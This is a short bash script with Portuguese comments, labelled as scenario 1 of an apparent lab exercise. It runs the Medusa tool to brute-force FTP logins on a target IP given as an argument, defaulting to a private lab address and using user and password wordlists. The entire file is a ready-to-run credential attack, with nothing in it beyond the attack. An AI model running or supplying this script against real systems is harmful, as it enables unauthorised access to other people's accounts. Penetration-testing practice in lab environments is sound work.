#!/bin/bash
# Cenário 1: Ataque de Força Bruta em FTP com Medusa
# Uso: ./ataque_ftp.sh <IP_ALVO>

TARGET=${1:-192.168.56.101}

echo "[*] Executando força bruta FTP em $TARGET..."
medusa -h "$TARGET" -U ../wordlists/users.txt -P ../wordlists/passwords.txt -M ftp -t 4 -f
